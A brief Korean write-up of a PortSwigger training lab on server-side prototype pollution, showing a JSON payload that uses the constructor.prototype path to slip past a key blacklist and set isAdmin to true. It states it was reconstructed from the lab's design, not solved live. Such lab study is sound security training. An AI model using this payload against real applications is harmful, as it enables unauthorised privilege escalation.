# 허술한 입력 필터를 우회하는 서버 측 프로토타입 오염

- 원문: [Lab](https://portswigger.net/web-security/prototype-pollution/server-side/lab-bypassing-flawed-input-filters-for-server-side-prototype-pollution)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

허술한 입력 필터를 우회하는 서버 측 오염.

## 풀이

`constructor.prototype` 경로나 중첩/인코딩으로 필터를 피한다.

```
{"constructor":{"prototype":{"isAdmin":true}}}
```

## 포인트

- 키 블랙리스트를 대체 경로로 우회.
